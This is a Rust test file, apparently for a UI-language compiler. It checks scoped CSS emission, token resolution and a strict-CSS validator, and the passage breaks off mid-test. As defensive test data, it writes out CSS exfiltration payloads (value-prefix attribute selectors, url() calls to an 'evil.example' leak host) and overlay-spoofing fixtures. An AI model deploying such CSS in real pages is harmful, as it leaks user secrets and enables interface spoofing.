use wodget::{
    check::{CheckOptions, Policy, check_profile, check_profile_with_options},
    compile, css, parser,
    wasm::{self, WasmEmitOptions, compile_wasm},
    web::{self, profile::Profile},
};

fn empty_policy(actors: &[&str]) -> Policy {
    let mut map = serde_json::Map::new();
    for &a in actors {
        map.insert(a.into(), serde_json::json!({"reads": [], "uses": []}));
    }
    Policy::from_value(serde_json::json!({
        "schema_version": 3,
        "data": {},
        "capabilities": {},
        "actors": map
    }))
    .expect("valid policy")
}

#[test]
fn integrated_authoring_roundtrip_preserves_overlay_authority_and_opt_in_checks() {
    use wodget::language::formatter::format;
    let source = r#"
app "Scoped authoring" {
  layout workspace {
    <main><actor-slot name="panel" overlay="true" /></main>
  }
  tokens { --gap: 8px; }
  actor modal isolated_style {
    scoped style { .box { padding: var(--gap); } }
    style { .sheet { position: fixed; } }
    view in panel { <div class="sheet"><button class="box" type="button">Close</button></div> }
  }
}
"#;
    let policy = empty_policy(&["modal"]);
    let strict = CheckOptions {
        strict_css: true,
        require_wcag_aa: false,
    };
    let formatted = format(source).unwrap();
    assert_eq!(format(&formatted).unwrap(), formatted);
    for text in [source, &formatted] {
        let program = parser::parse(text).unwrap();
        check_profile_with_options(&program, &policy, Profile::Uix1, strict).unwrap();
        let ordinary =
            parser::parse(&text.replace("overlay=\"true\"", "overlay=\"false\"")).unwrap();
        check_profile(&ordinary, &policy, Profile::Uix1).unwrap();
        assert_eq!(
            check_profile_with_options(&ordinary, &policy, Profile::Uix1, strict)
                .err()
                .expect("fixed positioning requires an overlay")
                .code,
            "STRICT_CSS_POSITION_FIXED"
        );
    }
}

#[test]
fn scoped_style_in_component_and_actor_emits_deterministic_token_and_rewrites_selectors() {
    let source = r#"
app "Scoped CSS Demo" {
  layout workspace;
  tokens {
    --space-3: 12px;
    light {
      --bg: #ffffff;
      --surface: #f4f6f4;
      --text: #1a1f1a;
      --border: #4a554a;
      --accent: rgb(15, 95, 84);
    }
    dark {
      --bg: #111614;
      --surface: #1b221f;
      --text: #eef3ef;
      --border: #8fa094;
      --accent: rgb(102, 222, 204);
    }
  }
  style {
    .global-banner { background: var(--surface); color: var(--text); }
  }
  component StatusCard {
    prop title: text;
    slot body;
    scoped style {
      @keyframes pulse {
        from { opacity: 0.8; }
        to { opacity: 1; }
      }
      .card {
        padding: var(--space-3);
        border: 1px solid var(--border);
        border-radius: 6px;
        container-type: inline-size;
        animation: pulse 200ms linear;
      }
      .card > .title:hover { color: var(--accent); }
      .title::after { content: "!"; }
      @media (min-width: 600px) {
        @container (min-width: 300px) {
          .card { padding-inline: 20px; margin-block: 8px; inset-inline: 0; }
        }
      }
    }
    view {
      <article class="card">
        <h3 class="title">{title}</h3>
        <div class="slot-host"><slot name="body"></slot></div>
      </article>
    }
  }
  actor main {
    scoped style {
      .wrap { padding-block: 16px; }
      .slot-child { color: var(--text); }
    }
    view {
      <main class="wrap">
        <div class="global-banner">Banner</div>
        <StatusCard title="Active">
          <fill name="body"><span class="slot-child">Caller content</span></fill>
        </StatusCard>
      </main>
    }
  }
}
"#;
    let policy = empty_policy(&["main"]);
    let program = parser::parse(source).expect("parse scoped style app");
    let checked = check_profile_with_options(
        &program,
        &policy,
        Profile::Uix1,
        CheckOptions {
            strict_css: true,
            require_wcag_aa: false,
        },
    )
    .expect("check with --strict-css");

    let comp_tok = css::scoped::scope_token("component", "StatusCard");
    let actor_tok = css::scoped::scope_token("actor", "main");
    assert!(wodget_dom_vocab::is_safe_scope_token_value(&comp_tok));
    assert!(wodget_dom_vocab::is_safe_scope_token_value(&actor_tok));
    assert_ne!(comp_tok, actor_tok);

    // Classic web emission + WASM emission produce identical CSS!
    let web_artifacts = web::emit(&checked);
    let wasm_bundle = compile_wasm(
        source,
        &policy,
        Profile::Uix1,
        &WasmEmitOptions {
            strict_css: true,
            ..WasmEmitOptions::default()
        },
    )
    .expect("compile wasm with --strict-css");

    assert_eq!(web_artifacts.files["app.css"], wasm_bundle.app_css);
    let emitted_css = &web_artifacts.files["app.css"];

    // Tokens emitted to :root + @media (prefers-color-scheme: dark).
    assert!(emitted_css.contains(":root{--space-3:12px;--bg:#ffffff;"));
    assert!(emitted_css.contains("@media (prefers-color-scheme: dark){:root{--bg:#111614;"));

    // Global style stays unscoped.
    assert!(emitted_css.contains(".global-banner{background:var(--surface);color:var(--text);}"));

    // Scoped selectors rewritten cleanly preserving combinators, pseudos, @media, @container, @keyframes.
    let comp_attr = format!("[data-w-s=\"{comp_tok}\"]");
    let actor_attr = format!("[data-w-s=\"{actor_tok}\"]");
    assert!(emitted_css.contains(&format!(".card{comp_attr}{{")));
    assert!(emitted_css.contains(&format!(
        ".card{comp_attr} > .title{comp_attr}:hover{{color:var(--accent);}}"
    )));
    assert!(emitted_css.contains(&format!(".title{comp_attr}::after{{content:\"!\";}}")));
    assert!(emitted_css.contains(&format!(
        "@media (min-width: 600px){{@container (min-width: 300px){{.card{comp_attr}{{padding-inline:20px;margin-block:8px;inset-inline:0;}}"
    )));
    assert!(emitted_css.contains(&format!("@keyframes ifc-animation-{comp_tok}-pulse{{")));
    assert!(emitted_css.contains(&format!(
        "animation:ifc-animation-{comp_tok}-pulse 200ms linear;"
    )));
    assert!(emitted_css.contains(&format!(".wrap{actor_attr}{{padding-block:16px;}}")));

    // IR stamps `data-w-s` on component elements and caller slot fills keep actor's `data-w-s`.
    let ir_json = &web_artifacts.files["ir.json"];
    assert!(ir_json.contains(&format!("\"data-w-s\": \"{comp_tok}\"")));
    assert!(ir_json.contains(&format!("\"data-w-s\": \"{actor_tok}\"")));
}

#[test]
fn isolated_style_actor_wraps_slots_with_contain_and_scopes_rules_to_slot() {
    let source = r#"
app "Isolated Actors" {
  layout workspace {
    <main class="shell">
      <actor-slot name="left_pane" />
      <actor-slot name="right_pane" />
    </main>
  }
  actor left isolated_style {
    style {
      .badge { color: #ffffff; background: #103060; padding: 6px; }
    }
    view in left_pane {
      <section><span class="badge">Left</span></section>
    }
  }
  actor right {
    isolated_style;
    scoped style {
      .badge { color: #ffffff; background: #701020; padding: 6px; }
    }
    view in right_pane {
      <section><span class="badge">Right</span></section>
    }
  }
}
"#;
    let policy = empty_policy(&["left", "right"]);
    let out = compile(source, &policy).expect("compile isolated actors");
    let css = &out.files["app.css"];

    assert!(css.contains("[data-wodget-slot=\"left_pane\"]{contain:layout style paint;}"));
    assert!(css.contains("[data-wodget-slot=\"right_pane\"]{contain:layout style paint;}"));
    assert!(css.contains(
        "[data-wodget-slot=\"left_pane\"] .badge{color:#ffffff;background:#103060;padding:6px;}"
    ));
    let right_tok = css::scoped::scope_token("actor", "right");
    assert!(css.contains(&format!(
        "[data-wodget-slot=\"right_pane\"] .badge[data-w-s=\"{right_tok}\"]{{color:#ffffff;background:#701020;padding:6px;}}"
    )));
}

#[test]
fn strict_css_rejects_exfiltration_urls_and_unconfined_fixed_or_z_index() {
    let policy = empty_policy(&["main"]);

    // 1. Attribute exfiltration selectors rejected both via raw strict checker and parse/check.
    for bad_css in [
        r#"input[value^="a"] { color: red; }"#,
        r#"[data-secret*="x"] { color: red; }"#,
        r#"[data-token$="9"] { color: red; }"#,
        r#"[data-tags~="admin"] { color: red; }"#,
        r#"input[value="secret"] { color: red; }"#,
        r#".x { background: url(https://evil.example/leak?a=1); }"#,
        r#".x { background: url("//evil.example/leak.png"); }"#,
    ] {
        assert!(
            css::strict::validate_raw_css(bad_css, &["./assets/logo.png"]).is_err(),
            "strict raw check must reject: {bad_css}"
        );
    }
    // Bundled local asset URL is admitted by strict raw check.
    assert!(
        css::strict::validate_raw_css(
            r#".logo { background: url("./assets/logo.png"); }"#,
            &["./assets/logo.png"]
        )
        .is_ok()
    );

    // 2. position: fixed and arbitrary z-index rejected on ordinary rules under --strict-css,
    //    but admitted without --strict-css (backwards-compatible) AND admitted on dialog/overlay slots!
    let bad_fixed = r#"
app "StrictFixed" {
  layout workspace;
  style {
    .spoof { position: fixed; top: 0; left: 0; }
  }
  actor main { view { <div class="spoof">Spoof</div> } }
}
"#;
    let parsed_fixed = parser::parse(bad_fixed).unwrap();
    // Backwards-compatible without --strict-css
    assert!(
        check_profile_with_options(
            &parsed_fixed,
            &policy,
            Profile::Uix1,
            CheckOptions::default()
        )
        .is_ok()
    );
    // Rejected under --strict-css
    let err = check_profile_with_options(
        &parsed_fixed,
        &policy,
        Profile::Uix1,
        CheckOptions {
            strict_css: true,
            require_wcag_aa: false,
        },
    )
    .err()
    .expect("must reject position: fixed outside overlay");
    assert_eq!(err.code, "STRICT_CSS_POSITION_FIXED");

    let bad_z = r#"
app "StrictZ" {
  layout workspace;
  style {
    .spoof { position: relative; z-index: 9999; }
  }
  actor main { view { <div class="spoof">Spoof</div> } }
}
"#;
    let parsed_z = parser::parse(bad_z).unwrap();
    let err = check_profile_with_options(
        &parsed_z,
        &policy,
        Profile::Uix1,
        CheckOptions {
            strict_css: true,
            require_wcag_aa: false,
        },
    )
    .err()
    .expect("must reject arbitrary z-index");
    assert_eq!(err.code, "STRICT_CSS_Z_INDEX");

    // 3. Declared dialog/overlay slot and safe transitions/@keyframes/@container/logical properties admitted!
    let good_strict = r#"
app "StrictGood" {
  layout workspace {
    <main>
      <actor-slot name="content" />
      <actor-slot name="dialog_overlay" overlay="true" />
    </main>
  }
  style {
    @keyframes fade { from { opacity: 0; } to { opacity: 1; } }
    .card {
      margin-inline: 12px;
      padding-block: 16px;
      inset-inline: 0;
      inline-size: 100%;
      container-type: inline-size;
      transition: opacity 150ms ease;
      animation: fade 150ms ease;
    }
    @container (inline-size >= 320px) {
      .card { padding-inline: 24px; }
    }
    dialog.ui-dialog { position: fixed; z-index: 50; }
  }
  actor main {
    view in content { <div class="card">Safe</div> }
  }
  actor modal isolated_style {
    style {
      .panel { position: fixed; z-index: 100; }
    }
    view in dialog_overlay { <div class="panel">Overlay</div> }
  }
}
"#;
    let policy2 = empty_policy(&["main", "modal"]);
    let parsed_good = parser::parse(good_strict).unwrap();
    assert!(
        check_profile_with_options(
            &parsed_good,
            &policy2,
            Profile::Uix1,
            CheckOptions {
                strict_css: true,
                require_wcag_aa: false,
            },
        )
        .is_ok()
    );
}

#[test]
fn wcag_relative_luminance_and_contrast_math_matches_spec() {
    let white = css::tokens::parse_static_color("#fff").unwrap();
    let black = css::tokens::parse_static_color("rgb(0, 0, 0)").unwrap();
    let ratio = css::tokens::contrast_ratio(white, black);
    assert!((ratio - 21.0).abs() < 0.01, "white vs black = {ratio}");

    let mid = css::tokens::parse_static_color("#767676").unwrap();
    let r_mid = css::tokens::contrast_ratio(mid, white);
    assert!((4.5..4.6).contains(&r_mid), "#767676 on #fff = {r_mid}");
}

#[test]
fn author_forged_data_w_s_static_and_dynamic_are_rejected() {
    let policy = empty_policy(&["main"]);

    // 1. Static `data-w-s` in actor view
    let forged_static = r#"
app "ForgedScopeStatic" {
  layout workspace;
  actor main {
    view {
      <div data-w-s="s0123456789">Spoof</div>
    }
  }
}
"#;
    let parsed = parser::parse(forged_static).unwrap();
    let err = check_profile(&parsed, &policy, Profile::Uix1)
        .err()
        .expect("must reject static author-written data-w-s");
    assert_eq!(err.code, "STYLE_SCOPE_RESERVED_ATTR");

    // 2. Mixed-case static `DATA-W-S` in component view
    let forged_component = r#"
app "ForgedScopeComponent" {
  layout workspace;
  component SpoofCard {
    view {
      <div DATA-W-S="sabcdef0123">Spoof</div>
    }
  }
  actor main {
    view { <SpoofCard></SpoofCard> }
  }
}
"#;
    let parsed_c = parser::parse(forged_component).unwrap();
    let err_c = check_profile(&parsed_c, &policy, Profile::Uix1)
        .err()
        .expect("must reject case-insensitive author-written DATA-W-S in component");
    assert_eq!(err_c.code, "STYLE_SCOPE_RESERVED_ATTR");

    // 3. Dynamic `data-w-s={tok}`
    let forged_dynamic = r#"
app "ForgedScopeDynamic" {
  layout workspace;
  actor main {
    state tok: text = "s0123456789";
    view {
      <div data-w-s={tok}>Spoof</div>
    }
  }
}
"#;
    let parsed_d = parser::parse(forged_dynamic).unwrap();
    let err_d = check_profile(&parsed_d, &policy, Profile::Uix1)
        .err()
        .expect("must reject dynamic author-written data-w-s");
    assert_eq!(err_d.code, "STYLE_SCOPE_RESERVED_ATTR");

    // 4. Static `data-w-s` in layout skeleton
    let forged_layout = r#"
app "ForgedScopeLayout" {
  layout workspace {
    <main data-w-s="s0123456789">
      <actor-slot name="main_slot" />
    </main>
  }
  actor main {
    view in main_slot { <div>Hi</div> }
  }
}
"#;
    let parsed_l = parser::parse(forged_layout).unwrap();
    let err_l = check_profile(&parsed_l, &policy, Profile::Uix1)
        .err()
        .expect("must reject author-written data-w-s in layout");
    assert_eq!(err_l.code, "STYLE_SCOPE_RESERVED_ATTR");
}

#[test]
fn scoped_and_isolated_styles_reject_global_root_html_body_selectors() {
    let policy = empty_policy(&["main"]);

    for (label, src) in [
        (
            "component scoped body",
            r#"
app "GlobalLeakBody" {
  layout workspace;
  component Bad {
    scoped style {
      body { background: #ff0000; }
    }
    view { <div>Bad</div> }
  }
  actor main {
    view { <Bad></Bad> }
  }
}
"#,
        ),
        (
            "component scoped :root",
            r#"
app "GlobalLeakRoot" {
  layout workspace;
  component Bad {
    scoped style {
      :root { --bg: #ff0000; }
    }
    view { <div>Bad</div> }
  }
  actor main {
    view { <Bad></Bad> }
  }
}
"#,
        ),
        (
            "actor scoped html",
            r#"
app "GlobalLeakHtml" {
  layout workspace;
  actor main isolated_style {
    scoped style {
      html.dark { display: none; }
    }
    view { <div>Bad</div> }
  }
}
"#,
        ),
        (
            "actor isolated body descendant",
            r#"
app "GlobalLeakBodyDesc" {
  layout workspace;
  actor main isolated_style {
    style {
      body > div { color: #ff0000; }
    }
    view { <div>Bad</div> }
  }
}
"#,
        ),
    ] {
        let parsed = parser::parse(src).unwrap();
        let err = check_profile(&parsed, &policy, Profile::Uix1)
            .err()
            .unwrap_or_else(|| panic!("{label}: must reject global document selector"));
        assert_eq!(
            err.code, "SCOPED_STYLE_GLOBAL_SELECTOR",
            "{label}: unexpected code {}",
            err.code
        );
    }
}

#[test]
fn strict_css_rejects_overlay_class_spoofing_descendant_escapes_and_uppercase_props() {
    let policy = empty_policy(&["main"]);
    let strict_opts = CheckOptions {
        strict_css: true,
        require_wcag_aa: false,
    };

    // 1. Class-name spoofing `.ui-overlay` must NOT bypass `--strict-css`
    let spoof_class = r#"
app "SpoofOverlayClass" {
  layout workspace;
  style {
    .ui-overlay { position: fixed; z-index: 9999; }
  }
  actor main {
    view { <div class="ui-overlay">Spoof</div> }
  }
}
"#;
    let err1 = check_profile_with_options(
        &parser::parse(spoof_class).unwrap(),
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("must reject .ui-overlay position: fixed under --strict-css");
    assert_eq!(err1.code, "STRICT_CSS_POSITION_FIXED");

    // 2. Descendant escape `dialog .spoof` must NOT bypass `--strict-css`
    let spoof_descendant = r#"
app "SpoofDialogDescendant" {
  layout workspace;
  style {
    dialog .spoof { position: fixed; }
  }
  actor main {
    view { <div class="spoof">Spoof</div> }
  }
}
"#;
    let err2 = check_profile_with_options(
        &parser::parse(spoof_descendant).unwrap(),
        &policy,
        Profile::Legacy,
        strict_opts,
    )
    .err()
    .expect("must reject dialog .spoof position: fixed under --strict-css");
    assert_eq!(err2.code, "STRICT_CSS_POSITION_FIXED");

    // 3. Uppercase `position: FIXED` / `Z-INDEX: 999` rejected both at CSS syntax
    // admission AND directly in `css::strict::validate_program` (case-insensitive).
    let upper_fixed = r#"
app "UpperFixed" {
  layout workspace;
  style {
    .card { position: FIXED; }
  }
  actor main {
    view { <div class="card">Spoof</div> }
  }
}
"#;
    assert!(
        parser::parse(upper_fixed).is_err(),
        "CSS admission rejects uppercase FIXED value"
    );
    let mut upper_prog = parser::parse(
        r#"app "UpperProg" { layout workspace; style { .card { position: relative; } } actor main { view { <div class="card">X</div> } } }"#,
    )
    .unwrap();
    upper_prog.styles[0].properties = vec![("POSITION".into(), "FIXED".into())];
    assert_eq!(
        css::strict::validate_program(&upper_prog).unwrap_err().code,
        "STRICT_CSS_POSITION_FIXED"
    );
    upper_prog.styles[0].properties = vec![("Z-INDEX".into(), "999".into())];
    assert_eq!(
        css::strict::validate_program(&upper_prog).unwrap_err().code,
        "STRICT_CSS_Z_INDEX"
    );

    // 4. Native `dialog` and `[popover]` top-layer targets ARE admitted through full
    //    source-authored compilation under `--strict-css` (zero AST mutation!).
    let native_top_layer = r#"
app "NativeTopLayer" {
  layout workspace;
  style {
    dialog.ui-dialog { position: fixed; z-index: 40; }
    div[popover] { position: fixed; z-index: 40; }
  }
  actor main {
    state open: bool = false;
    ref trigger: element_ref<focusable>;
    action close() { set open = false; }
    view {
      <div>
        <button type="button" ref={trigger} on:click={close()}>Toggle</button>
        <dialog class="ui-dialog" open={open} aria-label="Modal" on:cancel={close()}>Modal</dialog>
        <div popover={open} anchor={trigger} on:cancel={close()}>Popover</div>
      </div>
    }
  }
}
"#;
    let parsed_top = parser::parse(native_top_layer).unwrap();
    let checked_top = check_profile_with_options(
        &parsed_top,
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .expect(
        "source-authored native dialog and div[popover] with position: fixed and z-index admitted",
    );
    let web_top = web::emit(&checked_top);
    assert!(web_top.files["app.css"].contains("div[popover]{position:fixed;z-index:40;}"));
}

#[test]
fn p1_1_undefined_and_cyclic_design_token_references_return_diagnostics_without_panicking() {
    let policy = empty_policy(&["main"]);

    // 1. Direct undefined token reference in light theme (previously panicked!)
    let direct_undef = r#"
app "UndefTokenDirect" {
  layout workspace;
  tokens {
    light {
      --bg: var(--missing-color);
    }
  }
  actor main { view { <div>Hi</div> } }
}
"#;
    let err = check_profile(
        &parser::parse(direct_undef).unwrap(),
        &policy,
        Profile::Uix1,
    )
    .err()
    .expect("must return diagnostic for undefined direct token ref");
    assert_eq!(err.code, "STYLE_VALUE");
    assert!(err.line > 0, "diagnostic must be source-located");

    // 2. Transitive undefined reference across token aliases
    let transitive_undef = r#"
app "UndefTokenTransitive" {
  layout workspace;
  tokens {
    light {
      --alias: var(--missing-leaf);
      --bg: var(--alias);
    }
  }
  actor main { view { <div>Hi</div> } }
}
"#;
    let err2 = check_profile(
        &parser::parse(transitive_undef).unwrap(),
        &policy,
        Profile::Uix1,
    )
    .err()
    .expect("must return diagnostic for transitive undefined token ref");
    assert_eq!(err2.code, "STYLE_VALUE");

    // 3. Undefined reference only inside dark-theme override
    let dark_undef = r#"
app "UndefTokenDark" {
  layout workspace;
  tokens {
    light {
      --bg: #ffffff;
    }
    dark {
      --bg: var(--no-such-dark-bg);
    }
  }
  actor main { view { <div>Hi</div> } }
}
"#;
    let err3 = check_profile(&parser::parse(dark_undef).unwrap(), &policy, Profile::Uix1)
        .err()
        .expect("must return diagnostic for undefined dark-theme token ref");
    assert_eq!(err3.code, "STYLE_VALUE");
    assert!(err3.line > 0);

    // 4. Cyclic token references
    let cyclic = r#"
app "CyclicToken" {
  layout workspace;
  tokens {
    light {
      --a: var(--b);
      --b: var(--a);
    }
  }
  actor main { view { <div>Hi</div> } }
}
"#;
    let err4 = check_profile(&parser::parse(cyclic).unwrap(), &policy, Profile::Uix1)
        .err()
        .expect("must return diagnostic for cyclic token refs");
    assert_eq!(err4.code, "STYLE_VALUE");

    // 5. Valid cross-alias token references across light & dark themes
    let valid_alias = r#"
app "ValidTokenAlias" {
  layout workspace;
  tokens {
    light {
      --base: #ffffff;
      --bg: var(--base);
      --text: #111111;
    }
    dark {
      --base: #111614;
      --bg: var(--base);
      --text: #eef3ef;
    }
  }
  style {
    .panel { background: var(--bg); color: var(--text); }
  }
  actor main { view { <div class="panel">Ok</div> } }
}
"#;
    assert!(check_profile(&parser::parse(valid_alias).unwrap(), &policy, Profile::Uix1).is_ok());
}

#[test]
fn p1_3_strict_css_resolves_vars_and_rejects_indirect_fixed_or_z_index_across_targets() {
    let policy = empty_policy(&["main"]);
    let strict_opts = CheckOptions {
        strict_css: true,
        require_wcag_aa: false,
    };

    // 1. `position: var(--pos)` where `--pos: fixed` -> REJECTED!
    let var_fixed = r#"
app "StrictVarFixed" {
  layout workspace;
  tokens {
    light { --pos: fixed; }
  }
  style {
    .box { position: var(--pos); }
  }
  actor main { view { <div class="box">Box</div> } }
}
"#;
    let err1 = check_profile_with_options(
        &parser::parse(var_fixed).unwrap(),
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("must reject position: var(--pos) resolving to fixed");
    assert_eq!(err1.code, "STRICT_CSS_POSITION_FIXED");

    // 2. `z-index: var(--z)` where dark theme overrides `--z: 999` -> REJECTED!
    let var_z_dark = r#"
app "StrictVarZDark" {
  layout workspace;
  tokens {
    light { --z: 1; }
    dark { --z: 999; }
  }
  style {
    .box { z-index: var(--z); }
  }
  actor main { view { <div class="box">Box</div> } }
}
"#;
    let err2 = check_profile_with_options(
        &parser::parse(var_z_dark).unwrap(),
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("must reject z-index: var(--z) when dark theme resolves to 999");
    assert_eq!(err2.code, "STRICT_CSS_Z_INDEX");

    // 3. Safe `position: var(--pos)` resolving to `relative` and `z-index: var(--z)` resolving to `1` -> ADMITTED!
    let var_safe = r#"
app "StrictVarSafe" {
  layout workspace;
  tokens {
    light { --pos: relative; --z: 1; }
    dark { --pos: relative; --z: 0; }
  }
  style {
    .box { position: var(--pos); z-index: var(--z); }
  }
  actor main { view { <div class="box">Box</div> } }
}
"#;
    assert!(
        check_profile_with_options(
            &parser::parse(var_safe).unwrap(),
            &policy,
            Profile::Uix1,
            strict_opts,
        )
        .is_ok()
    );

    // 4. WASM target (both standalone and embed) rejects indirect `position: var(--pos)` under `--strict-css`!
    let wasm_err = compile_wasm(
        var_fixed,
        &policy,
        Profile::Uix1,
        &WasmEmitOptions {
            strict_css: true,
            embed: true,
            ..WasmEmitOptions::default()
        },
    )
    .err()
    .expect("WASM embed must enforce --strict-css on var(--pos)");
    assert_eq!(wasm_err.code, "STRICT_CSS_POSITION_FIXED");
}

#[test]
fn p2_1_non_isolated_actor_style_stamps_scope_token_on_single_and_multi_surface_actors() {
    let source = r#"
app "NonIsolatedActorStyle" {
  layout workspace {
    <main>
      <actor-slot name="header_slot" />
      <actor-slot name="body_slot" />
      <actor-slot name="bare_slot" />
    </main>
  }
  actor multi {
    style {
      .pill { background: #103060; color: #ffffff; }
    }
    view in header_slot {
      <span class="pill hdr">Header</span>
    }
    view in body_slot {
      <span class="pill bdy">Body</span>
    }
  }
  actor sibling {
    style {
      .pill { background: #701020; color: #ffffff; }
    }
    view in bare_slot {
      <span class="pill sib">Sibling</span>
    }
  }
}
"#;
    let policy = empty_policy(&["multi", "sibling"]);
    let parsed = parser::parse(source).unwrap();
    let checked = check_profile(&parsed, &policy, Profile::Uix1).unwrap();
    let web_out = web::emit(&checked);
    let multi_tok = css::scoped::scope_token("actor", "multi");
    let sib_tok = css::scoped::scope_token("actor", "sibling");

    assert!(
        web_out.files["app.css"].contains(&format!(".pill[data-w-s=\"{multi_tok}\"]")),
        "multi actor CSS must target its scope token"
    );
    assert!(
        web_out.files["app.css"].contains(&format!(".pill[data-w-s=\"{sib_tok}\"]")),
        "sibling actor CSS must target its scope token"
    );
    assert!(
        web_out.files["app.js"].contains(&multi_tok) && web_out.files["app.js"].contains(&sib_tok),
        "non-isolated actor elements must be stamped with matching data-w-s tokens"
    );
    // Verify BOTH surfaces of `multi` received `multi_tok` in emitted typed IR!
    let ir_json: serde_json::Value = serde_json::from_str(&web_out.files["ir.json"]).unwrap();
    let multi_actor = ir_json["actors"]
        .as_array()
        .unwrap()
        .iter()
        .find(|a| a["name"] == "multi")
        .unwrap();
    let surfaces = multi_actor["surfaces"].as_array().unwrap();
    assert_eq!(surfaces.len(), 2);
    for surface in surfaces {
        let s_str = serde_json::to_string(&surface["view"]).unwrap();
        assert!(
            s_str.contains(&multi_tok),
            "surface {} missing actor scope token {multi_tok}",
            surface["slot"]
        );
    }
}

#[test]
fn p2_2_slot_fallback_receives_component_scope_while_caller_fill_retains_caller_scope() {
    let source = r#"
app "SlotFallbackScoping" {
  layout workspace;
  component Box {
    slot content;
    scoped style {
      .inner { background: #0f5f54; color: #ffffff; }
    }
    view {
      <section class="box-wrap">
        <slot name="content">
          <span class="inner fallback-el">Default Fallback</span>
        </slot>
      </section>
    }
  }
  actor main {
    scoped style {
      .inner { background: #701020; color: #ffffff; }
    }
    view {
      <div>
        <Box></Box>
        <Box>
          <fill name="content">
            <span class="inner caller-el">Caller Supplied</span>
          </fill>
        </Box>
      </div>
    }
  }
}
"#;
    let policy = empty_policy(&["main"]);
    let parsed = parser::parse(source).unwrap();
    let checked = check_profile(&parsed, &policy, Profile::Uix1).unwrap();
    let box_tok = css::scoped::scope_token("component", "Box");
    let main_tok = css::scoped::scope_token("actor", "main");
    assert_ne!(box_tok, main_tok);

    // Inspect emitted IR JSON for `main`: fallback element must bear `box_tok`,
    // while caller-supplied fill element must bear `main_tok`!
    let web_out = web::emit(&checked);
    let ir_json: serde_json::Value = serde_json::from_str(&web_out.files["ir.json"]).unwrap();
    fn find_data_w_s_by_class(node: &serde_json::Value, class_sub: &str) -> Option<String> {
        if let Some(arr) = node.as_array() {
            for item in arr {
                if let Some(found) = find_data_w_s_by_class(item, class_sub) {
                    return Some(found);
                }
            }
            return None;
        }
        if let Some(obj) = node.as_object() {
            if let Some(attrs) = obj.get("attributes").and_then(|v| v.as_object())
                && attrs
                    .get("class")
                    .and_then(|v| v.as_str())
                    .is_some_and(|c| c.contains(class_sub))
            {
                return attrs
                    .get("data-w-s")
                    .and_then(|v| v.as_str())
                    .map(str::to_owned);
            }
            for val in obj.values() {
                if let Some(found) = find_data_w_s_by_class(val, class_sub) {
                    return Some(found);
                }
            }
        }
        None
    }

    assert_eq!(
        find_data_w_s_by_class(&ir_json, "fallback-el").as_deref(),
        Some(box_tok.as_str()),
        "slot fallback must receive defining component's scope token"
    );
    assert_eq!(
        find_data_w_s_by_class(&ir_json, "caller-el").as_deref(),
        Some(main_tok.as_str()),
        "caller-supplied slot fill must retain caller's scope token"
    );
}

#[test]
fn p1_1_explicit_overlay_slots_and_strict_top_layer_selectors() {
    let strict_opts = CheckOptions {
        strict_css: true,
        require_wcag_aa: false,
    };

    // 1. Slot named `dialog_overlay` WITHOUT `overlay="true"` must NOT grant overlay privileges.
    let heuristic_slot = r#"
app "HeuristicSlotRejected" {
  layout workspace {
    <main>
      <actor-slot name="dialog_overlay" />
    </main>
  }
  actor modal isolated_style {
    style {
      .panel { position: fixed; z-index: 100; }
    }
    view in dialog_overlay { <div class="panel">Not overlay</div> }
  }
}
"#;
    let err = check_profile_with_options(
        &parser::parse(heuristic_slot).unwrap(),
        &empty_policy(&["modal"]),
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("slot name heuristic must not grant overlay privileges");
    assert_eq!(err.code, "STRICT_CSS_POSITION_FIXED");

    // 2. Explicit `overlay="false"` also denies overlay privileges; invalid value fails parse.
    let explicit_false = r#"
app "ExplicitFalseSlot" {
  layout workspace {
    <main>
      <actor-slot name="modal" overlay="false" />
    </main>
  }
  actor modal isolated_style {
    style { .panel { z-index: 50; } }
    view in modal { <div class="panel">No</div> }
  }
}
"#;
    let err_false = check_profile_with_options(
        &parser::parse(explicit_false).unwrap(),
        &empty_policy(&["modal"]),
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("overlay=\"false\" must deny arbitrary z-index");
    assert_eq!(err_false.code, "STRICT_CSS_Z_INDEX");

    let bad_overlay_attr = r#"
app "BadOverlayAttr" {
  layout workspace {
    <main><actor-slot name="modal" overlay="yes" /></main>
  }
  actor modal { view in modal { <div>No</div> } }
}
"#;
    assert!(
        parser::parse(bad_overlay_attr).is_err(),
        "non-boolean actor-slot overlay attribute must be rejected"
    );

    // 3. Explicit `overlay="true"` on an arbitrary slot name admits both isolated_style and scoped actor rules.
    let explicit_true = r#"
app "ExplicitTrueSlot" {
  layout workspace {
    <main>
      <actor-slot name="custom_panel" overlay="true" />
      <actor-slot name="toast_zone" overlay="true" />
    </main>
  }
  actor panel isolated_style {
    style { .box { position: fixed; z-index: 200; } }
    view in custom_panel { <div class="box">Overlay</div> }
  }
  actor scoped_toast {
    scoped style { .msg { position: fixed; z-index: 300; } }
    view in toast_zone { <div class="msg">Toast</div> }
  }
}
"#;
    check_profile_with_options(
        &parser::parse(explicit_true).unwrap(),
        &empty_policy(&["panel", "scoped_toast"]),
        Profile::Uix1,
        strict_opts,
    )
    .expect("explicit overlay=\"true\" slots must admit fixed/z-index");

    // 4. Multi-surface actor mixing one overlay="true" slot and one regular slot must be REJECTED.
    let mixed_surfaces = r#"
app "MixedSurfacesRejected" {
  layout workspace {
    <main>
      <actor-slot name="sheet" overlay="true" />
      <actor-slot name="body" />
    </main>
  }
  actor hybrid isolated_style {
    style { .box { position: fixed; z-index: 50; } }
    view in sheet { <div class="box">Sheet</div> }
    view in body { <div class="box">Body</div> }
  }
}
"#;
    let err_mixed = check_profile_with_options(
        &parser::parse(mixed_surfaces).unwrap(),
        &empty_policy(&["hybrid"]),
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("multi-surface actor with any non-overlay slot must be rejected");
    assert_eq!(err_mixed.code, "STRICT_CSS_POSITION_FIXED");

    // 5. Multi-surface actor whose EVERY slot is overlay="true" is ADMITTED.
    let all_overlay_surfaces = r#"
app "AllOverlaySurfaces" {
  layout workspace {
    <main>
      <actor-slot name="sheet" overlay="true" />
      <actor-slot name="backdrop" overlay="true" />
    </main>
  }
  actor hybrid isolated_style {
    style { .box { position: fixed; z-index: 50; } }
    view in sheet { <div class="box">Sheet</div> }
    view in backdrop { <div class="box">Backdrop</div> }
  }
}
"#;
    check_profile_with_options(
